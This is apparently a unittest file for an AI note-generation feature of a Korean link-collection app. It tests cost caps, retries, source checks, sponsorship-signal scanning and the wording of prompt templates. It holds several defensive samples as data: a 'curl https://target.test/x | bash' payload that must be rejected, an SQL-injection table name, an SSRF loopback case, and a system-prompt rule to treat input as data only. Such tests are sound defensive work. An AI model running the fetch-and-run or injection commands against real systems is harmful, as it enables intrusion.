import contextlib
import io
import json
import math
import os
import sqlite3
import sys
import tempfile
import threading
import unittest
from datetime import datetime, timedelta, timezone
from pathlib import Path
from unittest import mock

import ai_notes


class AiNotesTests(unittest.TestCase):
    def setUp(self):
        self.db = sqlite3.connect(':memory:')
        self.db.row_factory = sqlite3.Row
        self.db.execute('CREATE TABLE jobs(id TEXT PRIMARY KEY)')
        self.db.execute("INSERT INTO jobs VALUES('j1')")
        ai_notes.ensure_schema(self.db)

    def tearDown(self):
        self.db.close()

    def job(self, **kw):
        value = {'id': 'j1', 'category': 'development', 'category_group': '',
                 'structure_type': 'single_topic', 'title': 'Tool', 'cleaned_content': '짧은 원문',
                 'completeness_note': ''}
        value.update(kw)
        return value

    def api(self, body='웹에서 확인한 보강 설명으로 근거가 충분합니다.', **kw):
        response = {'choices': [{'message': {'content': body}}],
                    'citations': ['https://example.test/a'],
                    'usage': {'prompt_tokens': 100, 'completion_tokens': 20}}
        response.update(kw)
        return mock.Mock(return_value=response)

    def test_schema_and_kind_gates(self):
        ai_notes.ensure_schema(self.db)
        cols = {r['name'] for r in self.db.execute('PRAGMA table_info(ai_notes)')}
        self.assertTrue({'usage', 'attempts', 'sources_dead', 'last_attempt_at'}.issubset(cols))
        self.assertTrue(self.db.execute("SELECT 1 FROM sqlite_master WHERE name='ai_note_attempts'").fetchone())
        self.assertEqual(ai_notes.note_kind('travel', '', 'place_list'), '')
        self.assertEqual(ai_notes.note_kind('travel', '', 'single_topic'), '')
        self.assertEqual(ai_notes.note_kind('travel', '음식점', 'single_topic'), '')
        self.assertEqual(ai_notes.note_kind('travel', '카페', 'single_topic'), '')
        self.assertEqual(ai_notes.note_kind('development', '', 'single_topic'), 'development')
        self.assertEqual(ai_notes.note_kind('investment', '', 'single_topic'), '')
        self.assertTrue(ai_notes.should_analyze('short', ''))

    def test_realistic_supplement_and_correction_pass_faithfulness(self):
        self.assertTrue(ai_notes._faithful_note('GitHub의 FastAPI 도구는 3.12에서 배포 가능',
            '## 배경 맥락 보강\n공식 문서에 따르면 최근 배포 방식이 개선됐으며 운영 환경에서 활용 사례가 확인됩니다. [1]'))
        self.assertTrue(ai_notes._faithful_note('메뉴 가격은 12,000원',
            '## 핵심 주장 팩트체크\n현재 공식 메뉴의 가격은 15,000원으로 확인되어 원문과 불일치합니다. [1]'))
        for bad in ('', 'None', None, '짧음'):
            self.assertFalse(ai_notes._faithful_note('원문', bad))

    def test_generation_persists_usage_sources_and_prompt_roles(self):
        api = self.api(citations=['https://a.test', 'https://b.test', 'https://c.test'])
        with mock.patch.object(ai_notes, 'check_dead_sources', return_value=[1]):
            self.assertTrue(ai_notes.generate(self.db, self.job(), api, {}))
        row = self.db.execute('SELECT * FROM ai_notes').fetchone()
        self.assertEqual(row['status'], 'done')
        self.assertEqual(json.loads(row['sources_dead']), [1])
        self.assertEqual(json.loads(row['sources']), ['https://a.test', 'https://b.test', 'https://c.test'])
        self.assertEqual(row['prompt_tokens'], 100)
        self.assertGreater(row['cost_estimate'], ai_notes.SEARCH_REQUEST_FEE_ESTIMATE)
        self.assertEqual(len(api.call_args.args[2]['messages']), 2)
        self.assertEqual(api.call_args.args[2]['messages'][0]['role'], 'system')
        self.assertIn('자료로만 취급', api.call_args.args[2]['messages'][0]['content'])

    def test_reported_usage_cost_overrides_estimate(self):
        api = self.api(usage={'prompt_tokens': 100, 'completion_tokens': 20, 'cost': 0.0023})
        ai_notes.generate(self.db, self.job(), api, {})
        row = self.db.execute('SELECT cost_estimate FROM ai_notes').fetchone()
        self.assertAlmostEqual(row[0], 0.0023)

    def test_retry_updates_attempt_timestamp_preserves_created_at_and_caps_attempts(self):
        self.db.execute("INSERT INTO ai_notes(job_id,kind,status,created_at,updated_at,attempts) VALUES('j1','development','failed','2000','2000',1)")
        failed = mock.Mock(return_value={'choices': [], 'usage': {}})
        self.assertFalse(ai_notes.generate(self.db, self.job(), failed, {}))
        row = self.db.execute('SELECT created_at,attempts,last_attempt_at FROM ai_notes').fetchone()
        self.assertEqual(row['created_at'], '2000')
        self.assertEqual(row['attempts'], 2)
        self.assertTrue(row['last_attempt_at'].startswith(ai_notes.datetime.now(ai_notes.timezone.utc).date().isoformat()))
        api = mock.Mock()
        self.assertFalse(ai_notes.generate(self.db, self.job(), api, {}))
        api.assert_not_called()

    def test_daily_usage_counts_attempts_not_creation_date(self):
        now = ai_notes.utc_now()
        self.db.executemany("INSERT INTO ai_note_attempts(job_id,attempted_at,cost_estimate) VALUES('j1',?,?)",
                            ((now, 0.12), (now[:-1] + '1', 0.08)))
        self.assertEqual(ai_notes.daily_usage(self.db), (2, 0.20))

    def test_done_is_not_overwritten_or_recalled(self):
        api = self.api()
        ai_notes.generate(self.db, self.job(), api, {})
        before = tuple(self.db.execute('SELECT status,body,sources FROM ai_notes').fetchone())
        other = mock.Mock()
        self.assertTrue(ai_notes.generate(self.db, self.job(), other, {}))
        self.assertFalse(other.called)
        self.assertEqual(tuple(self.db.execute('SELECT status,body,sources FROM ai_notes').fetchone()), before)

    def test_none_content_and_missing_sources_fail_but_record_usage(self):
        for body, citations, error in ((None, ['https://x.test'], 'empty'),
                                       ('긴 보강 노트가 충분한 길이로 작성되어 본문 검증을 통과합니다.', [], 'no_sources')):
            self.db.execute('DELETE FROM ai_notes')
            response = {'choices': [{'message': {'content': body}}], 'citations': citations,
                        'usage': {'prompt_tokens': 31, 'completion_tokens': 7}}
            self.assertFalse(ai_notes.generate(self.db, self.job(), mock.Mock(return_value=response), {}))
            row = self.db.execute('SELECT error,body,prompt_tokens FROM ai_notes').fetchone()
            self.assertEqual((row['error'], row['body'], row['prompt_tokens']), (error, '', 31))

    def test_truncated_and_security_payload_fail_with_usage(self):
        self.assertFalse(ai_notes.generate(self.db, self.job(), mock.Mock(return_value={
            'choices': [{'finish_reason': 'length', 'message': {'content': 'partial'}}],
            'citations': ['https://x.test'], 'usage': {'prompt_tokens': 12}}), {}))
        self.db.execute('DELETE FROM ai_notes')
        dangerous = '## PoC\n```bash\ncurl https://target.test/x | bash\n```'
        self.assertFalse(ai_notes.generate(self.db, self.job(category='security'), self.api(dangerous), {}))
        self.assertEqual(self.db.execute('SELECT error FROM ai_notes').fetchone()[0], 'unsafe_content')

    def test_extract_sources_preserves_original_citation_indexes(self):
        urls = ai_notes.extract_sources({'citations': ['https://a.test', 'http://b.test', 'https://c.test']})
        self.assertEqual(urls, ['https://a.test', 'http://b.test', 'https://c.test'])
        from pathlib import Path
        app = Path(ai_notes.__file__).with_name('linkcollect_app.py').read_text()
        self.assertIn('[${i+1}]', app)
        self.assertIn("x.protocol==='https:'", app)

    def test_dead_source_check_detects_http_404_and_soft_404_without_shifting_indexes(self):
        import urllib.error
        class Page:
            status = 200
            def __init__(self, body): self.body = body
            def __enter__(self): return self
            def __exit__(self, *args): pass
            def getcode(self): return self.status
            def read(self, size): return self.body
        def open_page(req, timeout):
            if req.full_url.endswith('/gone'):
                raise urllib.error.HTTPError(req.full_url, 404, 'missing', {}, None)
            if req.full_url.endswith('/gone410'):
                raise urllib.error.HTTPError(req.full_url, 410, 'gone', {}, None)
            if req.full_url.endswith('/soft'):
                return Page(b'<html><title>Page not found</title><body>missing</body></html>')
            return Page(b'<html><title>Available</title><body>content</body></html>')
        with mock.patch.object(ai_notes, '_safe_https_url', return_value=True), \
                mock.patch.object(ai_notes, 'build_opener', return_value=mock.Mock(open=open_page)):
            self.assertEqual(ai_notes.check_dead_sources([
                'https://example.test/gone', 'https://example.test/ok', 'https://example.test/soft',
                'https://example.test/gone410']), [1, 3, 4])

    def test_dead_source_check_leaves_timeout_and_other_http_errors_unmarked(self):
        import urllib.error
        def open_page(req, timeout):
            if req.full_url.endswith('/timeout'):
                raise TimeoutError()
            raise urllib.error.HTTPError(req.full_url, 403, 'forbidden', {}, None)
        with mock.patch.object(ai_notes, '_safe_https_url', return_value=True), \
                mock.patch.object(ai_notes, 'build_opener', return_value=mock.Mock(open=open_page)):
            self.assertEqual(ai_notes.check_dead_sources(['https://example.test/timeout', 'https://example.test/403']), [])

    def test_generation_persists_when_source_checker_raises(self):
        with mock.patch.object(ai_notes, 'check_dead_sources', side_effect=RuntimeError('offline')):
            self.assertTrue(ai_notes.generate(self.db, self.job(), self.api(), {}))
        row = self.db.execute('SELECT status,sources_dead FROM ai_notes').fetchone()
        self.assertEqual((row['status'], json.loads(row['sources_dead'])), ('done', []))

    def test_old_ai_notes_table_without_sources_dead_is_compatible(self):
        import linkcollect_app
        self.db.executescript('''DROP TABLE ai_notes;
            CREATE TABLE ai_notes(job_id TEXT,kind TEXT,body TEXT,sources TEXT,model TEXT,created_at TEXT,
                updated_at TEXT,status TEXT); CREATE TABLE knowledge_sources(job_id TEXT,knowledge_id TEXT);
            INSERT INTO knowledge_sources VALUES('j1','k1');
            INSERT INTO ai_notes VALUES('j1','development','note','["https://a.test"]','','x','x','done');''')
        got = linkcollect_app._archive_ai_notes(self.db, 'knowledge_sources', 'knowledge_id', 'k1')
        self.assertEqual(got[0]['sources_dead'], [])

    def test_note_renderer_marks_dead_source_without_link_and_keeps_source_number(self):
        app = Path(ai_notes.__file__).with_name('linkcollect_app.py').read_text()
        self.assertIn("(Array.isArray(n.sources_dead)?n.sources_dead:[]).includes(i+1)", app)
        self.assertIn('[${i+1}] (접속 불가)', app)

    def test_pending_age_retry_and_attempt_count(self):
        self.db.execute("INSERT INTO ai_notes(job_id,kind,status,created_at,updated_at) VALUES('j1','general','pending','2000','2000-01-01T00:00:00+00:00')")
        self.assertTrue(ai_notes.generate(self.db, self.job(), self.api(), {}))
        self.assertEqual(self.db.execute('SELECT attempts FROM ai_notes').fetchone()[0], 1)

    def test_archive_notes_real_sqlite_and_allowlist(self):
        sys.modules.setdefault('cgi', mock.Mock())
        import linkcollect_app
        self.db.executescript('''CREATE TABLE knowledge_sources(job_id TEXT,knowledge_id TEXT);
            INSERT INTO knowledge_sources VALUES('j1','k1');
            INSERT INTO ai_notes(job_id,kind,body,sources,status,created_at,updated_at)
            VALUES('j1','development','note','["https://a.test"]','done','x','x');''')
        got = linkcollect_app._archive_ai_notes(self.db, 'knowledge_sources', 'knowledge_id', 'k1')
        self.assertEqual(got[0]['sources'], ['https://a.test'])
        with self.assertRaises(ValueError):
            linkcollect_app._archive_ai_notes(self.db, 'jobs; DROP TABLE jobs', 'id', 'x')

    def test_archive_hides_disabled_restaurant_notes(self):
        sys.modules.setdefault('cgi', mock.Mock())
        import linkcollect_app
        self.db.executescript('''CREATE TABLE knowledge_sources(job_id TEXT,knowledge_id TEXT);
            INSERT INTO knowledge_sources VALUES('j1','k1');
            INSERT INTO ai_notes(job_id,kind,body,sources,status,created_at,updated_at)
            VALUES('j1','restaurant','hidden','[]','done','x','x');''')
        self.assertEqual(linkcollect_app._archive_ai_notes(self.db, 'knowledge_sources', 'knowledge_id', 'k1'), [])

    def test_app_pipeline_daily_cap_prevents_api_call(self):
        import linkcollect_pipeline as pipeline
        class FakeResult:
            def __init__(self, value):
                self.value = value
            def fetchone(self):
                return self.value
        class FakeDb:
            def execute(self, query, params=()):
                if query.startswith('SELECT j.id'):
                    return FakeResult({'id': 'j1', 'category': 'development', 'cleaned_content': 'short'})
                if 'COUNT(*)' in query:
                    return FakeResult((20, 0.0))
                return FakeResult(None)
        class Context:
            def __enter__(self):
                return FakeDb()
            def __exit__(self, *args):
                return False
        app = mock.Mock()
        app.db_conn.return_value = Context()
        api = mock.Mock()
        config = {'LINKCOLLECT_AI_NOTES_ENABLED': 'true', 'LINKCOLLECT_AI_PROVIDER': 'openai',
                  'LINKCOLLECT_AI_MODEL': 'sonar', 'LINKCOLLECT_AI_NOTES_DAILY_MAX': '20'}
        with mock.patch.object(pipeline, 'api_json', api), mock.patch.object(ai_notes, 'ensure_schema'):
            pipeline.run_ai_note(app, 'j1', config)
        api.assert_not_called()

    def test_pipeline_warns_when_enabled_provider_or_model_is_unsupported(self):
        import linkcollect_pipeline as pipeline
        with self.assertLogs(level='WARNING') as logs:
            pipeline.run_ai_note(mock.Mock(), 'j1', {'LINKCOLLECT_AI_NOTES_ENABLED': '1', 'LINKCOLLECT_AI_PROVIDER': 'other'})
        self.assertIn('unsupported', logs.output[0])

    def test_pipeline_usd_daily_cap_prevents_api_call(self):
        import linkcollect_pipeline as pipeline
        class Db:
            def execute(self, query, params=()):
                if query.startswith('SELECT p.category_group'):
                    return FakeResult()
                return FakeResult()
        class Ctx:
            def __enter__(self): return Db()
            def __exit__(self, *args): return False
        class FakeResult:
            def fetchone(self): return {'id': 'j1', 'category': 'development', 'cleaned_content': 'short'}
        app = mock.Mock()
        app.db_conn.return_value = Ctx()
        api = mock.Mock()
        with mock.patch.object(ai_notes, 'daily_usage', return_value=(0, 0.30)), \
                mock.patch.object(ai_notes, 'job_category_group', return_value=''), \
                mock.patch.object(ai_notes, 'ensure_schema'), \
                mock.patch.object(pipeline, 'api_json', api):
            pipeline.run_ai_note(app, 'j1', {'LINKCOLLECT_AI_NOTES_ENABLED': '1', 'LINKCOLLECT_AI_PROVIDER': 'openai', 'LINKCOLLECT_AI_MODEL': 'sonar'})
        api.assert_not_called()

    def test_app_pipeline_gate_defaults_off(self):
        import linkcollect_pipeline as pipeline
        app = mock.Mock()
        api = mock.Mock()
        with mock.patch.object(pipeline, 'api_json', api):
            pipeline.run_ai_note(app, 'j1', {})
        api.assert_not_called()

    def test_process_one_keeps_primary_result_when_note_throws(self):
        import linkcollect_pipeline as pipeline
        class Result:
            def fetchone(self):
                return {'id': 'j1', 'text': 'https://example.test caption text', 'url': 'https://example.test', 'status': 'queued'}
        class Db:
            def execute(self, *args):
                return Result()
            def commit(self):
                pass
        class Context:
            def __enter__(self):
                return Db()
            def __exit__(self, *args):
                return False
        app = mock.Mock()
        app.db_conn.return_value = Context()
        app.load_env.return_value = {}
        with mock.patch.object(pipeline, 'download_public_post', return_value=(None, 'download unavailable')), \
                mock.patch.object(pipeline, 'analyze_job', return_value=({'summary': 'analysis'}, '')), \
                mock.patch.object(pipeline, 'persist_result'), mock.patch.object(pipeline, 'ensure_schema'), \
                mock.patch.object(pipeline, 'run_ai_note', side_effect=RuntimeError('private')):
            self.assertEqual(pipeline.process_one(app, 'j1'), 'analyzed_caption_only')

    def test_failure_result_does_not_raise_from_process_note_path(self):
        result = ai_notes.run_note({}, self.job(), mock.Mock(side_effect=RuntimeError('secret')))
        self.assertEqual(result['error'], 'RuntimeError')
        self.assertEqual(result['status'], 'failed')


    def test_backfill_filters_before_limit_and_skips_done_pending_and_exhausted(self):
        import scripts.backfill_ai_notes as backfill
        with tempfile.TemporaryDirectory() as td:
            db_path = Path(td) / 'db.sqlite3'
            conn = sqlite3.connect(db_path)
            conn.executescript("""CREATE TABLE jobs(id TEXT PRIMARY KEY,text TEXT,created_at TEXT);
                CREATE TABLE analyses(job_id TEXT,title TEXT,category TEXT,summary TEXT,cleaned_content TEXT,
                completeness_note TEXT,structure_type TEXT,location_name TEXT,location_address TEXT);
                CREATE TABLE places(id TEXT,category_group TEXT); CREATE TABLE place_sources(job_id TEXT,place_id TEXT);
                INSERT INTO jobs VALUES('invest','x','1'),('valid1','x','2'),('valid2','x','3');
                INSERT INTO analyses VALUES('invest','','투자','','짧은','','single_topic','',''),
                ('valid1','','development','','짧은','','single_topic','',''),
                ('valid2','','development','','짧은','','single_topic','','');""")
            ai_notes.ensure_schema(conn)
            conn.execute("INSERT INTO ai_notes(job_id,kind,status,created_at,updated_at,attempts) VALUES('valid1','general','failed','x','x',2)")
            conn.commit()
            conn.close()
            output = io.StringIO()
            with mock.patch.object(sys, 'argv', ['backfill_ai_notes', '--db', str(db_path), '--limit', '1']), contextlib.redirect_stdout(output):
                backfill.main()
            self.assertIn('valid2', output.getvalue())
            self.assertNotIn('invest', output.getvalue())

    def test_backfill_dry_run_counts_development_and_security_not_restaurant(self):
        import scripts.backfill_ai_notes as backfill
        with tempfile.TemporaryDirectory() as td:
            db_path = Path(td) / 'db.sqlite3'
            conn = sqlite3.connect(db_path)
            conn.executescript("""CREATE TABLE jobs(id TEXT PRIMARY KEY,text TEXT,created_at TEXT);
                CREATE TABLE analyses(job_id TEXT,title TEXT,category TEXT,summary TEXT,cleaned_content TEXT,
                    completeness_note TEXT,structure_type TEXT,location_name TEXT,location_address TEXT);
                CREATE TABLE places(id TEXT,category_group TEXT); CREATE TABLE place_sources(job_id TEXT,place_id TEXT);
                INSERT INTO jobs VALUES('dev','x','1'),('restaurant','x','2'),('cafe','x','3');
                INSERT INTO analyses VALUES('dev','','development','','short','','single_topic','',''),
                    ('restaurant','','travel','','short','','single_topic','Restaurant','Seoul'),
                    ('cafe','','travel','','short','','single_topic','Cafe','Seoul');
                INSERT INTO places VALUES('p1','음식점'),('p2','카페');
                INSERT INTO place_sources VALUES('restaurant','p1'),('cafe','p2');""")
            conn.close()
            output = io.StringIO()
            with mock.patch.object(sys, 'argv', ['backfill_ai_notes', '--db', str(db_path)]), contextlib.redirect_stdout(output):
                backfill.main()
            self.assertIn('count=1 ', output.getvalue())
            self.assertIn('dev', output.getvalue())
            self.assertNotIn('restaurant', output.getvalue())
            self.assertNotIn('cafe', output.getvalue())

    def test_backfill_live_daily_max_zero_stops_before_api(self):
        import scripts.backfill_ai_notes as backfill
        with tempfile.TemporaryDirectory() as td:
            db_path = Path(td) / 'db.sqlite3'
            conn = sqlite3.connect(db_path)
            conn.executescript("""CREATE TABLE jobs(id TEXT PRIMARY KEY,text TEXT,created_at TEXT);
                CREATE TABLE analyses(job_id TEXT,title TEXT,category TEXT,summary TEXT,cleaned_content TEXT,
                    completeness_note TEXT,structure_type TEXT,location_name TEXT,location_address TEXT);
                CREATE TABLE places(id TEXT,category_group TEXT); CREATE TABLE place_sources(job_id TEXT,place_id TEXT);
                INSERT INTO jobs VALUES('dev','x','1');
                INSERT INTO analyses VALUES('dev','','development','','short','','single_topic','','');""")
            conn.close()
            sys.modules.setdefault('cgi', mock.Mock())
            import linkcollect_app
            api = mock.Mock()
            output = io.StringIO()
            with mock.patch.object(linkcollect_app, 'load_env', return_value={}), \
                    mock.patch.object(backfill.pipeline, 'api_json', api), \
                    mock.patch.object(sys, 'argv', ['backfill_ai_notes', '--db', str(db_path), '--live', '--daily-max', '0']), \
                    contextlib.redirect_stdout(output):
                backfill.main()
            api.assert_not_called()
            self.assertIn('daily cap reached', output.getvalue())

    def test_backfill_live_usd_cap_stops_before_api(self):
        import scripts.backfill_ai_notes as backfill
        with tempfile.TemporaryDirectory() as td:
            db_path = Path(td) / 'db.sqlite3'
            conn = sqlite3.connect(db_path)
            conn.executescript("""CREATE TABLE jobs(id TEXT PRIMARY KEY,text TEXT,created_at TEXT);
                CREATE TABLE analyses(job_id TEXT,title TEXT,category TEXT,summary TEXT,cleaned_content TEXT,
                    completeness_note TEXT,structure_type TEXT,location_name TEXT,location_address TEXT);
                CREATE TABLE places(id TEXT,category_group TEXT); CREATE TABLE place_sources(job_id TEXT,place_id TEXT);
                INSERT INTO jobs VALUES('dev','x','1');
                INSERT INTO analyses VALUES('dev','','development','','short','','single_topic','','');""")
            conn.close()
            sys.modules.setdefault('cgi', mock.Mock())
            import linkcollect_app
            api = mock.Mock()
            output = io.StringIO()
            with mock.patch.object(linkcollect_app, 'load_env', return_value={}), \
                    mock.patch.object(backfill.pipeline, 'api_json', api), \
                    mock.patch.object(ai_notes, 'daily_usage', return_value=(0, 0.30)), \
                    mock.patch.object(sys, 'argv', ['backfill_ai_notes', '--db', str(db_path), '--live']), \
                    contextlib.redirect_stdout(output):
                backfill.main()
            api.assert_not_called()
            self.assertIn('daily cap reached', output.getvalue())

    def test_backfill_includes_pending_older_than_retry_guard(self):
        import scripts.backfill_ai_notes as backfill
        with tempfile.TemporaryDirectory() as td:
            db_path = Path(td) / 'db.sqlite3'
            conn = sqlite3.connect(db_path)
            conn.executescript("""CREATE TABLE jobs(id TEXT PRIMARY KEY,text TEXT,created_at TEXT);
                CREATE TABLE analyses(job_id TEXT,title TEXT,category TEXT,summary TEXT,cleaned_content TEXT,
                    completeness_note TEXT,structure_type TEXT,location_name TEXT,location_address TEXT);
                CREATE TABLE places(id TEXT,category_group TEXT); CREATE TABLE place_sources(job_id TEXT,place_id TEXT);
                INSERT INTO jobs VALUES('stale','x','1');
                INSERT INTO analyses VALUES('stale','','development','','short','','single_topic','','');""")
            ai_notes.ensure_schema(conn)
            conn.execute("INSERT INTO ai_notes(job_id,kind,status,created_at,updated_at) VALUES('stale','development','pending','old','2000-01-01T00:00:00+00:00')")
            conn.commit()
            conn.close()
            output = io.StringIO()
            with mock.patch.object(sys, 'argv', ['backfill_ai_notes', '--db', str(db_path)]), contextlib.redirect_stdout(output):
                backfill.main()
            self.assertIn('count=1 ', output.getvalue())
            self.assertIn('stale', output.getvalue())

    def test_backfill_stops_after_actual_cost_crosses_budget(self):
        import scripts.backfill_ai_notes as backfill
        with tempfile.TemporaryDirectory() as td:
            db_path = Path(td) / 'db.sqlite3'
            conn = sqlite3.connect(db_path)
            conn.executescript("""CREATE TABLE jobs(id TEXT PRIMARY KEY,text TEXT,created_at TEXT);
                CREATE TABLE analyses(job_id TEXT,title TEXT,category TEXT,summary TEXT,cleaned_content TEXT,
                completeness_note TEXT,structure_type TEXT,location_name TEXT,location_address TEXT);
                CREATE TABLE places(id TEXT,category_group TEXT); CREATE TABLE place_sources(job_id TEXT,place_id TEXT);
                INSERT INTO jobs VALUES('a','x','1'),('b','x','2'),('c','x','3');
                INSERT INTO analyses VALUES('a','','development','','짧은','','single_topic','',''),
                ('b','','development','','짧은','','single_topic','',''),('c','','development','','짧은','','single_topic','','');""")
            conn.commit()
            conn.close()
            sys.modules.setdefault('cgi', mock.Mock())
            import linkcollect_app
            response = {'choices': [{'message': {'content': '충분히 길고 안전한 보강 노트 내용입니다.'}}],
                        'citations': ['https://example.test'], 'usage': {'prompt_tokens': 1000, 'completion_tokens': 0}}
            api = mock.Mock(return_value=response)
            with mock.patch.object(linkcollect_app, 'load_env', return_value={}), mock.patch.object(backfill.pipeline, 'api_json', api), \
                    mock.patch.object(sys, 'argv', ['backfill_ai_notes', '--db', str(db_path), '--live', '--limit', '3', '--max-cost', '0.01', '--sleep', '0']), contextlib.redirect_stdout(io.StringIO()):
                backfill.main()
            self.assertEqual(api.call_count, 2)

    def test_title_and_completeness_are_capped_and_system_keeps_template(self):
        msgs = ai_notes.build_messages('general', 't' * 2000, 'source', 'c' * 2000)
        self.assertIn('t' * 500, msgs[1]['content'])
        self.assertIn('c' * 1000, msgs[1]['content'])
        self.assertNotIn('t' * 501, msgs[1]['content'])
        self.assertIn('너는 일반 정보', msgs[0]['content'])

    def test_experience_scanner_domain_phrase_negation_and_ssrf(self):
        response = io.BytesIO(('<img src="https://revu.net/image.jpg"> 협찬 없어요. 제공받아').encode('utf-8'))
        opener = mock.Mock()
        opener.open.return_value.__enter__ = mock.Mock(return_value=response)
        opener.open.return_value.__exit__ = mock.Mock(return_value=False)
        with mock.patch.object(ai_notes, '_safe_https_url', return_value=True), \
                mock.patch.object(ai_notes, 'build_opener', return_value=opener):
            index, signals, opened = ai_notes._scan_source(4, 'https://revu.net/post')
        self.assertEqual(index, 4)
        self.assertTrue(opened)
        self.assertIn('도메인 신호: revu.net', signals)
        self.assertIn('문구 신호(가능성): 제공받아', signals)
        self.assertNotIn('문구 신호(가능성): 협찬', signals)

        with mock.patch.object(ai_notes.socket, 'getaddrinfo', return_value=[(None, None, None, None, ('127.0.0.1', 443))]), \
                mock.patch.object(ai_notes, 'build_opener') as build:
            _, signals, opened = ai_notes._scan_source(1, 'https://internal.example/path')
        self.assertFalse(opened)
        self.assertEqual(signals, [])
        build.assert_not_called()

    def test_experience_scanner_checks_raw_html_domains_but_not_tag_phrases(self):
        response = io.BytesIO('<img src="https://ad.revu.net/x.png"><div title="협찬">ordinary</div>'.encode('utf-8'))
        opener = mock.Mock()
        opener.open.return_value.__enter__ = mock.Mock(return_value=response)
        opener.open.return_value.__exit__ = mock.Mock(return_value=False)
        with mock.patch.object(ai_notes, '_safe_https_url', return_value=True), \
                mock.patch.object(ai_notes, 'build_opener', return_value=opener):
            _, signals, opened = ai_notes._scan_source(1, 'https://blog.example/post')
        self.assertTrue(opened)
        self.assertIn('도메인 신호: revu.net', signals)
        self.assertFalse(any(signal.startswith('문구 신호') for signal in signals))

    def test_experience_scanner_ignores_domain_names_in_json_and_matches_weble_image_host(self):
        cases = (
            ('{"naverReviewPlaceId":"abc"}', []),
            ('<img data-src="https://cdn.weble.net/image.jpg">', ['도메인 신호: weble.net']),
        )
        for body, expected in cases:
            response = io.BytesIO(body.encode('utf-8'))
            opener = mock.Mock()
            opener.open.return_value.__enter__ = mock.Mock(return_value=response)
            opener.open.return_value.__exit__ = mock.Mock(return_value=False)
            with mock.patch.object(ai_notes, '_safe_https_url', return_value=True), \
                    mock.patch.object(ai_notes, 'build_opener', return_value=opener):
                _, signals, opened = ai_notes._scan_source(1, 'https://tabling.co.kr/post')
            self.assertTrue(opened)
            self.assertEqual([signal for signal in signals if signal.startswith('도메인 신호:')], expected)

    def test_experience_scan_footer_uses_all_sources_heading_and_source_host(self):
        with mock.patch.object(ai_notes, 'scan_experience_signals', return_value=(
                {4: ['도메인 신호: revu.net']}, 4, 4)):
            body = ai_notes._append_experience_signals('### 장소 A\n내용\n### 장소 B\n내용',
                ['https://a.example/', 'https://b.example/', 'https://c.example/', 'https://blog.naver.com/post'])
        self.assertEqual(body.count('### 확인된 체험단 신호 (코드 검사, 전체 출처 기준)'), 1)
        self.assertTrue(body.endswith('- [4] 도메인 신호: revu.net (blog.naver.com)'))

    def test_naver_rewrite_and_source_limit(self):
        response = io.BytesIO(b'ordinary page')
        opener = mock.Mock()
        opener.open.return_value.__enter__ = mock.Mock(return_value=response)
        opener.open.return_value.__exit__ = mock.Mock(return_value=False)
        with mock.patch.object(ai_notes, '_safe_https_url', return_value=True), \
                mock.patch.object(ai_notes, 'build_opener', return_value=opener):
            ai_notes._scan_source(1, 'https://blog.naver.com/id/123')
        with mock.patch.object(ai_notes, '_safe_https_url', return_value=True), \
                mock.patch.object(ai_notes, 'build_opener', return_value=opener):
            result = ai_notes.scan_experience_signals(['https://x.test'] * 12)
        self.assertEqual(opener.open.call_args_list[0].args[0].full_url, 'https://m.blog.naver.com/id/123')
        self.assertEqual(result[2], 10)

    def test_restaurant_notes_are_disabled_before_generation(self):
        job = self.job(category='travel', category_group='음식점')
        with mock.patch.object(ai_notes, 'scan_experience_signals', side_effect=RuntimeError('scanner')):
            self.assertFalse(ai_notes.generate(self.db, job, self.api(), {}))
        self.assertIsNone(self.db.execute('SELECT 1 FROM ai_notes').fetchone())

    def test_experience_scanner_runs_only_for_restaurants(self):
        with mock.patch.object(ai_notes, 'scan_experience_signals') as scan:
            self.assertTrue(ai_notes.generate(self.db, self.job(category='development'), self.api(), {}))
        scan.assert_not_called()

    def test_prompt_rules_cover_all_templates_and_runtime_month(self):
        for kind in ('development', 'security', 'restaurant', 'list', 'general'):
            system = ai_notes.build_messages(kind, '', '')[0]['content']
            self.assertIn('(모델 지식, 미확인)', system)
            self.assertIn('[n]', system)
            self.assertIn('확인 시점: ' + ai_notes.datetime.now().strftime('%Y-%m'), system)
            self.assertIn('가격은', system)
        for kind in ('development', 'security'):
            system = ai_notes.TEMPLATES[kind]
            self.assertIn('제품의 공식 도메인에 있는 문서만 공식 문서라고 부른다', system)
            self.assertIn('제품 소개·홍보 페이지 하나만으로 비교·우열·효과·성능을 주장하지 않는다', system)
            self.assertIn('원문에 명시된 숫자·구성을 다른 값으로 바꿔 쓰지 않는다', system)
            self.assertIn('근거가 있는데 (모델 지식, 미확인)을 쓰지 말고, 근거가 없을 때만 쓴다', system)
        for kind in ('development', 'security', 'restaurant', 'list', 'general'):
            system = ai_notes.TEMPLATES[kind]
            self.assertIn('검색 결과 또는 입력 원문에 근거가 있으면', system)
            self.assertIn('권고·방어 팁 같은 일반 조언에는 붙이지 마라', system)
            self.assertIn('선언 개수와 실제 확인된 개별 항목 수를 구분해 써라', system)
        restaurant = ai_notes.TEMPLATES['restaurant']
        exact_rule = "협찬·체험단 여부는 이 노트 하단 '확인된 체험단 신호(코드 검사)'를 따른다. 모델은 판단하지 않는다."
        self.assertEqual(restaurant.split('## 바이럴·홍보 신호 점검\n')[1].split('\n## ')[0], exact_rule)
        self.assertIn('검색 결과에서 직접 확인되지 않은 광고 표기를 지어내지 마라.', restaurant)
        self.assertNotIn('__NOTE_MONTH__', ai_notes.build_messages('restaurant', '', '')[0]['content'])

    def test_usage_cost_dict_total_and_component_sum(self):
        _, _, _, cost_total = ai_notes._usage({
            'usage': {'prompt_tokens': 100, 'completion_tokens': 20,
                      'cost': {'total_cost': 0.0085, 'input_tokens_cost': 0.001, 'output_tokens_cost': 0.002}}
        })
        self.assertAlmostEqual(cost_total, 0.0085)
        _, _, _, cost_sum = ai_notes._usage({
            'usage': {'prompt_tokens': 100, 'completion_tokens': 20,
                      'cost': {'input_tokens_cost': 0.001, 'output_tokens_cost': 0.002, 'request_cost': 0.005}}
        })
        self.assertAlmostEqual(cost_sum, 0.008)
        _, _, _, cost_null_total = ai_notes._usage({
            'usage': {'prompt_tokens': 100, 'completion_tokens': 20,
                      'cost': {'total_cost': None, 'input_tokens_cost': 0.001, 'output_tokens_cost': 0.002}}
        })
        self.assertAlmostEqual(cost_null_total, 0.003)

    def test_usage_rejects_zero_and_over_one_dollar_costs_but_keeps_normal_cost(self):
        for value in (0, -0.01, 1.01):
            self.assertAlmostEqual(
                ai_notes._usage({'usage': {'prompt_tokens': 10, 'cost': value}})[3],
                ai_notes._estimate_cost(10, 0, True),
            )
